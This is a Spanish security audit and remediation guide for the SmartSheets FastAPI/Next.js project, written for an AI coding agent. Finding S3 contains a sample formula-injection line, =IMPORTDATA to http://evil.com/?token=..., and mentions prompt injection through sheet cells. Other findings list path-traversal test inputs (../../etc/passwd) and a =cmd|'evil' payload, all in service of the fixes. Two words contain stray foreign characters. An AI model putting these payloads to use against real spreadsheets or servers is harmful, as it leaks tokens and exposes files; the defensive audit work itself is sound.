# Auditoría SmartSheets — Guía de Corrección para Agente IA

> **Documento único de referencia** para que un agente IA implemente TODAS las correcciones de forma profesional y quirúrgica, **sin romper lo que funciona**.
>
> - **Proyecto:** SmartSheets (monorepo Next.js 15 + FastAPI)
> - **Repo GitHub:** `https://github.com/tecnochat/SmartShhets` (rama `main`)
> - **Stack:** Backend Python 3.13 / FastAPI (Dockerfile) + Frontend Next.js 15 / React 19 (Nixpacks)
> - **Deploy:** Railway — 2 servicios (Backend root `/` + Frontend `apps/web`)
> - **Tests actuales backend:** 50 (declarados 48 en CLAUDE.md, desactualizado)
> - **Tests frontend:** 0
> - **Tests CI:** no existe `.github/workflows/`
>
> **REGLA DE ORO:** Antes de tocar cualquier archivo, ejecutar el "PASO 0" (compat-check). Después de cada cambio, ejecutar el "PASO 3" (verificación post-cambio). No eliminar funciones sin hacer `grep -r "nombre_funcion"` en todo el proyecto. No hardcodear URLs (usar `API_BASE` de `lib/api.ts`). No agregar dependencias sin verificar si ya existen. Dejar el código limpio (sin comentarios de debug, sin `print()` — usar `logging.getLogger()`).

---

## Tabla maestra de hallazgos

| ID | Severidad | Área | Archivo:linea | Resumen |
|----|-----------|------|---------------|---------|
| S1 | CRÍTICA | Seguridad | `backend/services/auth.py:32-37` | Auth fail-open cuando `API_KEY=""` |
| S2 | CRÍTICA | Seguridad | `backend/api/routes/chat.py:125-140` | IDOR en conversaciones (sin owner_id) |
| S3 | CRÍTICA | Seguridad | `backend/services/sheets_service.py:148,178` | Inyección fórmulas Sheets (`USER_ENTERED`) |
| S4 | CRÍTICA | Seguridad | `backend/services/local_storage.py:22-23` | Path traversal vía `sheet_name` |
| S5 | CRÍTICA | Seguridad | `backend/api/models/schemas.py:14` + `chat.py` | Sin rate-limit + `max_length` en `/chat` |
| S6 | CRÍTICA | Seguridad | `backend/api/routes/chat.py:107-112` | `str(exc)[:300]` filtrado al cliente |
| S7 | CRÍTICA | Seguridad frontend | `apps/web/next.config.ts:1-7` | Sin CSP ni headers HTTP de seguridad |
| S8 | CRÍTICA | Seguridad | `backend/api/routes/config.py:43-62` | `PUT /api/config` acepta apiKey sin auth estricta |
| S9 | CRÍTICA | Seguridad | `services/auth.py:38` | Comparación no constante-tiempo (`!=`) |
| P1 | CRÍTICA | Performance | `backend/api/routes/chat.py:26-28,56,71` | `_runtime` global mutable + reconstruir por request |
| P2 | CRÍTICA | Performance | `backend/services/memory_service.py:19,25` | SQLite no thread-safe + no multi-réplica |
| P3 | CRÍTICA | Performance | `backend/api/routes/chat.py:82-94` | SSE falso: TTFB >30s, Railway corta conexión |
| P4 | CRÍTICA | Producción | `backend/api/main.py:59-61` | `/health` cosmético (no chequea deps) |
| P5 | CRÍTICA | Producción | `backend/api/main.py:22-33` | Logging sin rotación + efímero sin Volume |
| P6 | CRÍTICA | Producción | `docker/Dockerfile.backend:1-19` | Contenedor como root + sin `.dockerignore` + sin multi-stage |
| P7 | CRÍTICA | Producción | `railway.json:7` + `apps/web/railway.json` | Sin `healthcheckPath` |
| P8 | CRÍTICA | Producción | `.github/` (no existe) | Sin CI/CD |
| P9 | CRÍTICA | Producción | `backend/api/routes/chat.py:57-58,74-77` | Modo demo silencioso enmascara caídas |
| Q1 | CRÍTICA | Calidad | `backend/api/routes/config.py:43-62` vs `chat.py:32-49` | `PUT /api/config` roto: no afecta al chat |
| Q2 | CRÍTICA | Calidad | `tools/sheets/registrar_*.py:51,61,56` | `chr(64+num_cols)` → datos perdidos >26 columnas |
| M1 | IMPORTANTE | Seguridad | `hybrid_storage.py:83,105,113,134,152` + `sheets_service.py:184` | PII en logs en claro |
| M2 | IMPORTANTE | Seguridad | `backend/api/main.py:46-48` | CORS `allow_credentials=True` con orígenes de env |
| M3 | IMPORTANTE | Seguridad | `apps/web/src/components/MessageBubble.tsx:49` | Markdown sin whitelist de URLs |
| M4 | IMPORTANTE | Seguridad | `apps/web/public/sw.js:23-35` | Service Worker cachea cross-origin y `/api/*` GET |
| M5 | IMPORTANTE | Seguridad | `apps/web/src/app/layout.tsx:33-45` | `dangerouslySetInnerHTML` + script inline |
| M6 | IMPORTANTE | Seguridad | `apps/web/src/lib/api.ts:3` | `API_BASE` no valida protocolo |
| M7 | IMPORTANTE | Seguridad | `api/routes/sheets.py:70-90` | `GET /sheets/local` vuelca toda la data |
| M8 | CRÍTICA | Frontend/móvil | `useSpeechRecognition.ts:90-106` + `ChatUI.tsx:64-114` | **Duplica mensajes transcritos por voz en móvil** |
| Q3 | IMPORTANTE | Calidad | `backend/config/settings.py` (todo) | Código muerto (nadie lo usa) |
| Q4 | IMPORTANTE | Calidad | `api/routes/sheets.py:16-67` | 3 endpoints stub mienten (`"Sample Spreadsheet"`) |
| Q5 | IMPORTANTE | Calidad | `backend/providers/deepseek.py:17-39` | Duplicado casi-clon de `openai.py` |
| Q6 | IMPORTANTE | Calidad | `backend/providers/openai.py:61-65` vs `deepseek.py:35-37` | Orden tool_calls/content inconsistente |
| Q7 | IMPORTANTE | Calidad | `backend/agent/core/agent.py:144` | `ToolCall` no importado (bug type-checking) |
| Q8 | IMPORTANTE | Calidad | Tests | 0 cobertura: providers, HybridStorage, auth negación, schema_manager, registrar_*, frontend |
| Q9 | IMPORTANTE | Calidad | `backend/requirements.txt:3-13` | Wildcards (`==1.*`, `==0.*`) builds no reproducibles |
| Q10 | IMPORTANTE | Calidad | `apps/web/public/sw.js:1` | `CACHE_NAME = "smartsheets-v1"` sin versionar entre deploys |
| Q11 | IMPORTANTE | Calidad | `backend/agent/core/agent.py:75` | Historial sin truncar → contexto crece sin cota |
| Q12 | IMPORTANTE | Calidad | `backend/agent/core/agent.py:144-189` | `_execute_tool_cycle` loop sin cota de profundidad |
| N1-N10 | MENOR | Varios | (ver §6) | Docs desactualizadas, logger inline, naming mixto, etc. |

---

# PASO 0 — Verificación pre-implementación (OBLIGATORIO antes de cualquier cambio)

Ejecutar estos comandos y confirmar que todo está verde **antes de tocar código**.

## 0.1 Backend tests (deben pasar 50/50)

```bash
cd backend && python -m pytest __tests__/ -q
```

> **Esperado:** `50 passed`. Si falla alguno, NO continuar hasta resolverlo.

## 0.2 Frontend build

```bash
cd apps/web && rm -rf .next && npx next build
```

> **Esperado:** build exitoso, 4 páginas estáticas.

## 0.3 Backend arranca

```bash
cd backend && python -m uvicorn api.main:app --port 8001 &
curl http://localhost:8001/health
# {"status":"ok"}
```

## 0.4 Chat endpoint responde

```bash
curl -X POST http://localhost:8001/api/chat \
  -H "Content-Type: application/json" \
  -d '{"message":"Hola"}'
```

> Si cualquiera falla, **NO continuar**.

---

# PASO 3 — Verificación post-cambio (después de CADA cambio)

```bash
# 1. Tests siguen pasando
cd backend && python -m pytest __tests__/ -q

# 2. Frontend build
cd apps/web && rm -rf .next && npx next build

# 3. Funcionalidad modificada con curl
# 4. Funcionalidades NO modificadas (probar 2 endpoints + chat normal)
```

---

# SECCIÓN A — Correcciones CRÍTICAS de Seguridad (S1–S9)

## A1. S1 — Auth fail-open

**Archivo:** `backend/services/auth.py:32-37`

**Problema:** Cuando `API_KEY` no está seteada en `.env`, `verify_api_key()` retorna `None` y **toda la API queda pública**. Los endpoints `/chat/history`, `/chat/conversations/{id}` (DELETE), `/api/sheets/local` se exponen sin protección.

**Código actual:**
```python
expected = _load_api_key()
if not expected:
    return None   # ← API abierta
```

**Solución esperada:**
- Si `API_KEY` está vacía Y el entorno es producción (`ENVIRONMENT=production` o no es localhost), retornar `401 Unauthorized` en vez de `None`.
- Solo permitir fail-open cuando `DEMO_MODE=true` (variable nueva) explícita.
- Al arranque (en ` lifespan` de FastAPI en `main.py`), loguear WARNING si `API_KEY` no está seteada.
- Documentar `API_KEY` y `DEMO_MODE` en `.env.example`.

**No tocar:** `services/__init__.py:3` (re-exporta `verify_api_key`), `api/dependencies.py` (inyecta con `Depends`). Solo tocar el cuerpo de `verify_api_key` y `_load_api_key`.

**Verificación post-cambio:**
```bash
# Sin API_KEY debe rechazar en modo prod
API_KEY= ENVIRONMENT=production python -m uvicorn api.main:app --port 8001 &
curl -X GET http://localhost:8001/api/chat/conversations -w "\n%{http_code}\n"
# Esperado: 401

# Con API_KEY debe permitir
API_KEY=test-key ENVIRONMENT=production python -m uvicorn api.main:app --port 8001 &
curl -H "X-API-Key: test-key" http://localhost:8001/api/chat/conversations
# Esperado: 200
```

**⚠️ Importante:** Los tests actuales (`backend/__tests__/conftest.py:17`) fuerzan `API_KEY=""` (rama abierta). Agregar 2 tests nuevos cubriendo (a) aceptación con `X-API-Key` correcto y (b) rechazo con key incorrecta/ausente en modo no-demo. No romper los tests existentes.

---

## A2. S2 — IDOR en conversaciones (sin owner_id)

**Archivos:** `backend/api/routes/chat.py:125-140`, `backend/services/memory_service.py`

**Problema:** Cualquiera con la API key global puede leer (`GET`) o borrar (`DELETE`) conversaciones ajenas. `DELETE /history` borra todo global. No existe `owner_id` en tabla `conversations`.

**Solución esperada:**
1. En `memory_service.py` (`_init_db`), agregar columna `owner_id TEXT NOT NULL DEFAULT 'default'` a la tabla `conversations` con `ALTER TABLE` si ya existe (migración con `PRAGMA table_info`).
2. Todos los endpoints de conversaciones deben aceptar `owner_id` (header `X-Owner-Id` o derivado de auth). Filtrar `WHERE owner_id = ?`.
3. `DELETE /history` debe requerir `owner_id` y solo borrar las del owner, salvo un endpoint admin separado.
4. Crear `AuthDepOwner = Annotated[str, Depends(get_owner_id)]` en `api/dependencies.py`.

**No tocar:** `chat.py:52-64` (`send_message`), `chat.py:67-104` (`stream_message`). Solo los endpoints `GET/DELETE /conversations*` y `/history`.

**Verificación post-cambio:**
```bash
# Dos owners, conversaciones no cruzables
curl -H "X-API-Key: k" -H "X-Owner-Id: userA" http://localhost:8001/api/chat/conversations
curl -H "X-API-Key: k" -H "X-Owner-Id: userB" http://localhost:8001/api/chat/conversations
# Listas independientes
```

---

## A3. S3 — Inyección de fórmulas Sheets (`USER_ENTERED`)

**Archivos:** `backend/services/sheets_service.py:148-150,178-181`

**Problema:** `valueInputOption="USER_ENTERED"` hace que Sheets interprete celdas que empiezan con `=` como fórmulas. Un usuario puede inyectar `=IMPORTDATA("http://evil.com/?token=...")`, `=HYPERLINK(...)`, `=IMAGE(...)`. Vector: prompt injection desde una celda de Sheets que el LLM後に registra.

**Solución esperada:**
- Cambiar `valueInputOption="USER_ENTERED"` por `"RAW"` en ambos sitios (`update` y `append`).
- O bien, manteniendo `USER_ENTERED` (si se quiere conservar interpretación de tipos), sanitizar prefijando `'` (apóstrofe) a cualquier valor que empiece con `=`, `+`, `-`, `@`.
- Función helper `_sanitize_cell(value: str) -> str` en `sheets_service.py` o `shared/helpers.py`.

**No tocar:** La firma de `update_row`/`append_row` (compatibilidad con tools). Solo el comportamiento interno del `valueInputOption` + agregar sanitization.

**Verificación:** Test nuevo en `__tests__/test_services.py` con un payload `=cmd|'evil'` que no debe interpretarse como fórmula.

---

## A4. S4 — Path traversal en LocalStorage

**Archivo:** `backend/services/local_storage.py:22-23`

**Problema:**
```python
def _sheet_path(name: str) -> str:
    return os.path.join(STORAGE_DIR, f"{name.lower().replace(' ', '_')}.json")
```
`sheet_name` viene del LLM vía tools y **no se sanea** `..`, `/`, `\`, rutas absolutas. Atacante puede leer/escribir archivos arbitrarios del servidor (`data/api.log`, `conversations.db`, módulos Python).

**Solución esperada:**
1. Validar `sheet_name` con regex `^[A-Za-z0-9_ áéíóúÁÉÍÓÚñ\-]{1,64}$`. Rechazar si contiene `/`, `\`, `..`, `:`.
2. Calcular `path = os.path.join(STORAGE_DIR, f"{safe}.json")` y verificar `os.path.realpath(path).startswith(os.path.realpath(STORAGE_DIR))`.
3. Levantar `ValueError(f"Invalid sheet name: {name}")` si falla. El caller (tools) ya captura excepciones y retorna ToolResult con `success=False`.

**No tocar:** `list_sheets()` (que itera `os.listdir`), `read_sheet`/`append_row` firmas. Solo `_sheet_path` y agregar validación al inicio de `read_sheet`, `append_row`, `crear_hoja`, `eliminar_registro`.

**Tests nuevos:** `__tests__/test_services.py` cubriendo `../../etc/passwd`, `C:/Windows/x`, nombre válido, nombre largo.

---

## A5. S5 — Sin rate-limit + max_length en `/chat`

**Archivos:** `backend/api/models/schemas.py:14-19`, `backend/api/routes/chat.py`

**Problema:** `ChatRequest.message` solo `min_length=1`, sin `max_length`. Sin rate-limit. Un payload de MBs dispara facturación del LLM sin freno.

**Solución esperada:**
1. En `schemas.py`:
   ```python
   class ChatRequest(BaseModel):
       message: str = Field(..., min_length=1, max_length=8000)
       conversation_id: str | None = None
   ```
2. Añadir `slowapi` (o `fastapi-limiter`) en `requirements.txt` y `main.py`:
   ```python
   from slowapi import Limiter
   limiter = Limiter(key_func=lambda req: req.client.host if req.client else "anon")
   app.state.limiter = limiter
   ```
3. Decorar endpoints:
   ```python
   @router.post("")
   @limiter.limit("30/minute")
   async def send_message(request: Request, body: ChatRequest, _auth: AuthDep):
   ```
4. Configurar timeouts en `providers/gemini.py` y `providers/claude.py` (OpenAI/DeepSeek ya tienen 60s).
5. Validar `ConfigUpdate.apiKey` con `max_length=200`.

**No tocar:** Firma pública de los endpoints, ni los providers que sí tienen timeout.

**Tests:** `test_api.py` cubriendo mensaje >8000 (esperado 422) y rate-limit exceeded (esperado 429).

---

## A6. S6 — `str(exc)` filtrado al cliente (info-leak + secret leak)

**Archivos:** `backend/api/routes/chat.py:63-64,98-100,107-112`, `backend/api/routes/config.py:131`

**Problema:**
```python
except Exception as exc:
    return ChatResponse(response=_format_error(str(exc)), timestamp=...)
```
`str(exc)` de providers SDK puede contener URLs internas, headers parciales, trozos de prompts, incluso API keys. Se envía al body HTTP (200, no 500 → invisible a monitoreo). El `_format_error` trunca a 300 chars pero no redacta.

**Solución esperada:**
1. En `_format_error`, devolver un mapa cerrado de mensajes amigables basados en substrings conocidos:
   - `"API_KEY_INVALID"` / `"API key not valid"` → `"🔑 **API Key inválida.**"`
   - `"429"` / `"RESOURCE_EXHAUSTED"` → `"⚠️ **Cuota agotada.**"`
   - Cualquier otro caso → `"❌ **Error interno.** ID: {error_id}"` donde `error_id` es `uuid4().hex[:8]`.
2. Loguear el errאoor completo server-side con `logger.exception("error_id=%s", error_id)`.
3. **NUNCA** devolver `str(exc)` crudo al cliente.

**No tocar:** La firma de `ChatResponse`. El mapa de substrings conocidos debe preservar los 2 mensajes actuales.

**Verificación:** Test con un provider mock que lanza `Exception("sk-abc123 in context")` → el cliente recibe `❌ **Error interno.** ID: xxxxxxxx`, no `sk-abc123`.

---

## A7. S7 — Sin CSP ni headers HTTP de seguridad (frontend)

**Archivo:** `apps/web/next.config.ts:1-7`

**Problema:** Config vacío `{}`. No hay CSP, HSTS, X-Frame-Options, Permissions-Policy.

**Solución esperada:**
```ts
import type { NextConfig } from "next";

const nextConfig: NextConfig = {
  reactStrictMode: true,
  poweredByHeader: false,
  compress: true,
  async headers() {
    return [{
      source: "/(.*)",
      headers: [
        { key: "Content-Security-Policy",
          value: "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self' https://*.up.railway.app http://localhost:8000; frame-ancestors 'none'; base-uri 'self'; form-action 'self'" },
        { key: "X-Content-Type-Options", value: "nosniff" },
        { key: "X-Frame-Options", value: "DENY" },
        { key: "Referrer-Policy", value: "strict-origin-when-cross-origin" },
        { key: "Permissions-Policy", value: "microphone=(self), geolocation=()" },
        { key: "Strict-Transport-Security", value: "max-age=63072000; includeSubDomains; preload" },
      ],
    }];
  },
};

export default nextConfig;
```

> **Nota sobre `'unsafe-inline'` en script-src:** hoy es necesario por el `dangerouslySetInnerHTML` de `layout.tsx` (M5). Cuando se haga M5 (eliminación del script inline), reducir a `'self'` con nonce.

**Verificación:**
```bash
cd apps/web && npx next build && npx next start
curl -I http://localhost:3000 | grep -i "content-security-policy"
# Debe mostrar la cabecera
```

**No tocar:** `apps/web/src/app/layout.tsx` (se hará en M5).

---

## A8. S8 — `PUT /api/config` acepta apiKey sin auth estricta

**Archivos:** `backend/api/routes/config.py:43-62`, `backend/api/routes/chat.py:32-49`

**Problema dual:**
1. `PUT /api/config` permite cambiar `apiKey`, `provider`, `model`, `sheetId` en runtime sin auth estricta (cuando `API_KEY=""`).
2. **Bug funcional:** `chat.py:_get_api_key` SOLO lee `os.getenv`, ignora `_config_store`. El ConfigPanel del frontend NO afecta al chat → funcionalidad expuesta rota.

**Solución esperada (elegir UNA vía coherente):**

**Vía recomendada (eliminar config runtime):**
- Eliminar `PUT /api/config` y `POST /api/config/test-key`.
- Eliminar `_config_store` de `api/store.py`.
- Dejar solo `GET /api/config` (estado de lectura) y `GET /api/sheets/local`.
- Actualizar `apps/web/src/components/ConfigPanel.tsx` para que muestre solo el estado (sin formularios de escritura) y un mensaje "Configura API Key y Google Sheets en las variables de entorno de Railway".
- Documentar en `.env.example` y `CLAUDE.md` que toda la configuración vive en `.env` (consistente con la nota existente).

**Vía alternativa (wirear el store):** Hacer que `chat.py:_get_api_key` consulte primero `_config_store` y luego `os.getenv`. Complejo y rompe singletons en multi-worker. **No recomendado.**

**No tocar:** `GET /api/config` (lo usa el ConfigPanel para mostrar estado), `GET /api/sheets/local` (lo consume el ConfigPanel).

**Verificación:** Los tests `test_api.py` que cubren `PUT /api/config` y `/test-key` deben actualizarse (eliminar o adaptar). Asegurarse que los tests restantes siguen pasando.

---

## A9. S9 — Comparación no constante-tiempo de API key

**Archivo:** `backend/services/auth.py:38`

**Problema:**
```python
if api_key is None or api_key != expected:
    raise HTTPException(401, ...)
```
`!=` permite timing-attack por carácter (teórico pero explotable).

**Solución:**
```python
import secrets
if api_key is None or not secrets.compare_digest(api_key, expected):
    raise HTTPException(status_code=401, detail="Invalid API key")
```

**No tocar:** La estructura del handler, solo la línea de comparación.

---

# SECCIÓN B — Correcciones CRÍTICAS de Performance y Producción (P1–P9, Q1, Q2)

## B1. P1 — `_runtime` global mutable + reconstruir por request

**Archivos:** `backend/api/routes/chat.py:26-28,56,71`, `backend/api/main.py`

**Problema:**
- `_runtime`, `_validator` son globales module-level.
- `_build_runtime()` se llama en CADA mensaje (`chat.py:56` y `chat.py:71`).
- `HybridStorageService.__init__` → `_try_connect_sheets()` → `SheetsService.connect()` → `googleapiclient.discovery.build()` = **+100-500ms por request**.
- Bajo concurrencia, una request puede sobreescribir `_runtime` mientras otra la usa → **race condition real**.

**Solución esperada:**
1. En `api/main.py`, usar lifespan de FastAPI para construir `AgentRuntime` **una vez** al arranque:
   ```python
   from contextlib import asynccontextmanager

   @asynccontextmanager
   async def lifespan(app: FastAPI):
       app.state.runtime = _build_runtime()
       app.state.memory_service = MemoryService()
       app.state.validator = ResponseValidator()
       yield
       # (no hay cleanup necesario)

   app = FastAPI(..., lifespan=lifespan)
   ```
2. En `chat.py`, reemplazar:
   ```python
   async def send_message(body: ChatRequest, request: Request, _auth: AuthDep):
       runtime = request.app.state.runtime
       if runtime is None:
           return ChatResponse(response="...modo demo...", timestamp=...)
       ...
   ```
3. Encapsular `_build_runtime()` en `main.py` (no en `chat.py`) o en `services/runtime_factory.py`.
4. Eliminar `global _runtime` y los globales module-level en `chat.py:26-28`.

**No tocar:** `_memory_service` y `_validator` si se prefieren mantener como singletons (funciona), pero reubicarlos en `app.state` para consistencia. La firma pública de los endpoints NO debe cambiar para el frontend.

**Verificación:**
- Test de 2 POST concurrentes a `/api/chat`: no debe haber error ni respuesta cruzada.
- Latencia de 2do mensaje debe bajar (no reconstruye runtime).

> **⚠️ Sincronizar con B2 (SQLite) y B3 (SSE):** el runtime cacheado sigue usando `run_in_executor` para no bloquear el event loop. La conexión SQLite sigue siendo problema (ver B2).

---

## B2. P2 — SQLite no thread-safe

**Archivo:** `backend/services/memory_service.py:19,25`

**Problema:**
- Una sola `Connection` con `check_same_thread=False` compartida entre event loop FastAPI y `run_in_executor` (40 threads default).
- Escrituras concurrentes → `database is locked` o corrupción.
- No soporta múltiples réplicas en Railway (cada contenedor tiene su FS → conversaciones divergentes).

**Solución esperada (mínima, sin migrar a Postgres):**
1. Reemplazar la conexión compartida por **pool per-thread** usando `threading.local()`:
   ```python
   import threading
   _local = threading.local()

   def _get_conn() -> sqlite3.Connection:
       if not hasattr(_local, "conn"):
           _local.conn = sqlite3.connect(DB_PATH, timeout=30, isolation_level=None)
           _local.conn.row_factory = sqlite3.Row
           _local.conn.execute("PRAGMA journal_mode=WAL")
           _local.conn.execute("PRAGMA busy_timeout=5000")
       return _local.conn
   ```
2. Documentar en `CLAUDE.md` que el sistema solo soporta **1 réplica** salvo migrar a Postgres.

**Solución escalable (recomendada para Etapa 2 SaaS):** Migrar a Postgres via Railway plugin. **No requerido para cerrar este hallazgo.**

**No tocar:** Las firmas públicas de `MemoryService` (`save_message`, `get_history`, `list_conversations`, `delete_conversation`, `clear_all`). Solo la gestión interna de conexión.

**Verificación:** Test de 10 threads llamando `save_message` concurrente sin `database is locked`.

---

## B3. P3 — SSE falso (TTFB >30s, Railway corta)

**Archivo:** `backend/api/routes/chat.py:82-104`

**Problema:**
- El endpoint `/chat/stream` ejecuta **todo** el `process_message` (varias llamadas LLM + tool calling) en `run_in_executor` y **recién después** streamea chunks de 4 chars con `await asyncio.sleep(0.015)` (líneas 91-94).
- TTFB = 15-60s → Railway/proxies cortan conexión idle ~30s.
- El cliente ve error → `useChat.ts:97-110` hace fallback a `/api/chat` (segunda petición) → **el "segundo fetch" del backend** que reportó el usuario.

**Solución esperada (mínima viable):**
1. Emitir `: keep-alive\n\n` cada 5 segundos mientras `process_message` corre:
   ```python
   async def event_stream():
       queue: asyncio.Queue = asyncio.Queue()

       def _worker():
           try:
               result = runtime.process_message(user_message=body.message, conversation_id=conv_id)
               asyncio.run_coroutine_threadsafe(queue.put(("done", result)), loop)
           except Exception as exc:
               asyncio.run_coroutine_threadsafe(queue.put(("error", exc)), loop)

       loop = asyncio.get_running_loop()
       fut = loop.run_in_executor(None, _worker)

       last_keepalive = time.monotonic()
       while not fut.done():
           try:
               kind, payload = await asyncio.wait_for(queue.get(), timeout=5)
           except asyncio.TimeoutError:
               yield ": keep-alive\n\n"
               continue
           if kind == "done": ...
           if kind == "error": ...
       ...
   ```
2. (Opcional/segunda fase) Implementar **streaming real** usando `provider.generate_response_stream` para que el texto llegue token a token, no en chunks artificiales de 4 chars al final.

**Solución más simple (recomendada como PRIMER fix):** emitir inmediatamente al iniciar el stream `data: {"type":"start"}\n\n` antes de invocar `run_in_executor`, y luego un heartbeat `: ping\n\n` cada 5s.

**No tocar:** La firma del endpoint (frontend ya parsea el SSE en `useChat.ts:69-95`). El evento `{"type":"done"}` con `conv_id` debe seguir idéntico.

**Verificación:**
- `/chat/stream` con un mensaje que toma 20s: el primer byte <1s (ping inicial).
- El frontend NO debe disparar el fallback de `useChat.ts:99` (que es la segunda petición).

> **MUY IMPORTANTE:** Este fix resolve el bug "se conecta dos veces al backend" que reportó el usuario.

---

## B4. P4 — Healthcheck cosmético

**Archivo:** `backend/api/main.py:59-61`

**Problema:** `/health` siempre `{"status":"ok"}` sin chequear SQLite, provider, Google Sheets. Railway no detecta degradación real.

**Solución esperada:**
- Crear **2 endpoints:**
  - `/health/live` → 200 siempre (process up).
  - `/health/ready` → chequea: SQLite `SELECT 1`, presencia de `ACTIVE_PROVIDER` + key correspondiente, y opcionalmente un HEAD a Google Sheets si está configurado. 503 si falta algo.
- Mantener `/health` (legacy) → alias a `/health/live` para no romper Railway deployments existentes.

**No tocar:** La ruta `/health` actual (sigue usándose en Railway). Solo agregar las nuevas.

**Verificación:**
```bash
curl http://localhost:8001/health/live   # → 200
curl http://localhost:8001/health/ready  # → 200 si todo ok, 503 si falta API key
```

---

## B5. P5 — Logging sin rotación

**Archivo:** `backend/api/main.py:22-33`

**Problema:**
- `FileHandler` plano → archivo crece infinito.
- En Railway sin Volume, `/app/data` es efímero → `api.log` y `conversations.db` se pierden en cada redeploy.

**Solución esperada:**
1. Reemplazar `FileHandler` por `RotatingFileHandler`:
   ```python
   from logging.handlers import RotatingFileHandler
   handlers = [
       logging.StreamHandler(sys.stdout),
       RotatingFileHandler(
           os.path.join(LOG_DIR, "api.log"),
           maxBytes=10 * 1024 * 1024,  # 10 MB
           backupCount=5,
           encoding="utf-8",
       ),
   ]
   ```
2. Documentar en `CLAUDE.md` y `README.md` que en Railway se debe criar un Volume montado en `/data` + variable `DATA_DIR=/data`. (Ya existe.)
3. Considerar `python-json-logger` para logs estructurados (opcional, segunda fase).

**No tocar:** La configuración de nivel INFO y el formato actual (puede mejorarse, pero no bloqueante). Solo el handler.

**Verificación:** Generar >10MB de logs y verificar que rota con sufijo `.1`, `.2`.

---

## B6. P6 — Docker inseguro (root + sin .dockerignore + sin multi-stage)

**Archivos:** `docker/Dockerfile.backend:1-19`, crear `docker/.dockerignore`

**Problema:**
- Contenedor corre como `root`.
- No hay `.dockerignore` → `COPY backend/ .` arrastra `__pycache__/`, `.env` (si existe), `data/*.db`, `.pytest_cache/`. El build context incluye también `.git/`.
- No multi-stage → imagen ~400-600MB.

**Solución esperada:**
```dockerfile
FROM python:3.13-slim AS builder
WORKDIR /app
COPY backend/requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt

FROM python:3.13-slim
RUN useradd -r -u 10001 app
WORKDIR /app

COPY --from=builder /usr/local/lib/python3.13/site-packages /usr/local/lib/python3.13/site-packages
COPY --from=builder /usr/local/bin/uvicorn /usr/local/bin/uvicorn
COPY backend/ .

RUN mkdir -p /app/data/sheets && chown -R app:app /app/data
USER app

EXPOSE 8000
HEALTHCHECK CMD python -c "import urllib.request,os; urllib.request.urlopen('http://localhost:' + os.environ.get('PORT', '8000') + '/health/live').read()" || exit 1

CMD ["sh", "-c", "uvicorn api.main:app --host 0.0.0.0 --port ${PORT:-8000}"]
```

Crear **`docker/.dockerignore`** (o root):
```
.git
apps/
.github/
node_modules/
__pycache__/
**/__pycache__/
**/*.pyc
**/.next/
**/node_modules/
.env
.env.*
**/data/*.db
**/data/*.db-shm
**/data/*.db-wal
**/data/*.log
.pytest_cache/
**/.pytest_cache/
```

**No tocar:** `railway.json` raíz (ya referencia `docker/Dockerfile.backend`).

**Verificación:**
```bash
docker build -f docker/Dockerfile.backend -t smartsheets-backend .
docker run --rm smartsheets-backend whoami   # → "app" (NO "root")
docker image inspect smartsheets-backend --format='{{.Size}}'  # → ~150 MB
```

---

## B7. P7 — `railway.json` sin `healthcheckPath`

**Archivos:** `railway.json:1-12` (raíz), `apps/web/railway.json:1-11`

**Solución esperada:**

`railway.json` (raíz, backend):
```json
{
  "$schema": "https://railway.app/railway.schema.json",
  "deploy": {
    "numReplicas": 1,
    "restartPolicyType": "ON_FAILURE",
    "restartPolicyMaxRetries": 10,
    "healthcheckPath": "/health/ready",
    "healthcheckTimeout": 30
  }
}
```

> **⚠️ IMPORTANTE:** NO declarar `"build"` en `railway.json` raíz — Railway autodetecta vía Dockerfile path. Eliminar el bloque `build` actual SI causa conflictos; sino dejarlo. Verificar antes de tocar (ver P7-notas).

`apps/web/railway.json` (frontend): está OK, no tocar.

**Verificación:** Redeploy en Railway y ver que el healthcheck usa `/health/ready`.

---

## B8. P8 — Sin CI/CD

**Crear:** `.github/workflows/ci.yml`

**Solución esperada:**
```yaml
name: CI

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

jobs:
  backend:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@v5
        with:
          python-version: '3.13'
      - run: pip install -r backend/requirements.txt pytest
      - run: cd backend && python -m pytest __tests__/ -v --maxfail=1

  frontend:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: '22'
      - run: cd apps/web && npm ci
      - run: cd apps/web && npx tsc --noEmit
      - run: cd apps/web && npm run build
```

**No tocar:** `package.json` (los scripts ya existen).

**Verificación:** Push al repo y verificar que las 2 jobs pasan en GitHub Actions.

---

## B9. P9 — Modo demo silencioso

**Archivos:** `backend/api/routes/chat.py:57-58,74-77`

**Problema:** Si falta API key, devuelve `200` con `"⚠️ Modo demostración..."` → monitoreo no detecta la caída.

**Solución esperada:**
- Mantener el cuerpo actual (mensaje ≠ error visible al usuario) pero retornar **HTTP 503** (o un header `X-Demo-Mode: true`) para que healthchecks/monitoreo detecten la degradación.
- O bien habilitar modo demo solo si `DEMO_MODE=true` explícito en env; por defecto devolver 503 `{"error": "provider_not_configured"}`.
- En `/chat/stream`, emitir `data: {"type":"demo"}\n\n` con status 503 también (o mantener 200 si se quiere mantener SSE, pero añadir header `X-Demo-Mode: true`).

**No tocar:** La lógica de `_build_runtime` y la firma del endpoint. Solo el status code/mensaje cuando runtime es None.

**Verificación:** `curl` sin API key → 503 + body demo (o 200 + header X-Demo-Mode, según vía elegida).

---

## B10. Q1 — `PUT /api/config` roto

**Ya cubierto en A8.** Al eliminar `PUT /api/config` y `POST /api/config/test-key` (vía recomendada), este hallazgo queda resuelto.

---

## B11. Q2 — `chr(64+num_cols)` en tools `registrar_*`

**Archivos:**
- `backend/tools/sheets/registrar_cliente.py:51`
- `backend/tools/sheets/registrar_gasto.py:61`
- `backend/tools/sheets/registrar_factura.py:56`

**Problema:** Usan `chr(64 + num_cols)` en vez de `column_letter(num_cols)` de `shared/helpers.py`. Para hojas con 27+ columnas, `chr(91)` = `[` inválido → fallback `"Z"` trunca columnas → **datos perdidos**. `insertar_fila.py:39` ya usa `column_letter` correctamente.

**Solución esperada:**
1. Reemplazar las 3 ocurrencias de `chr(64 + num_cols)` por `column_letter(num_cols)` (importar de `shared.helpers`).
2. O bien: extraer una función helper `_append_record(sheet_name, raw, fallback)` en `tools/sheets/_base.py` para las 3 tools (más limpio, reduce duplicación).
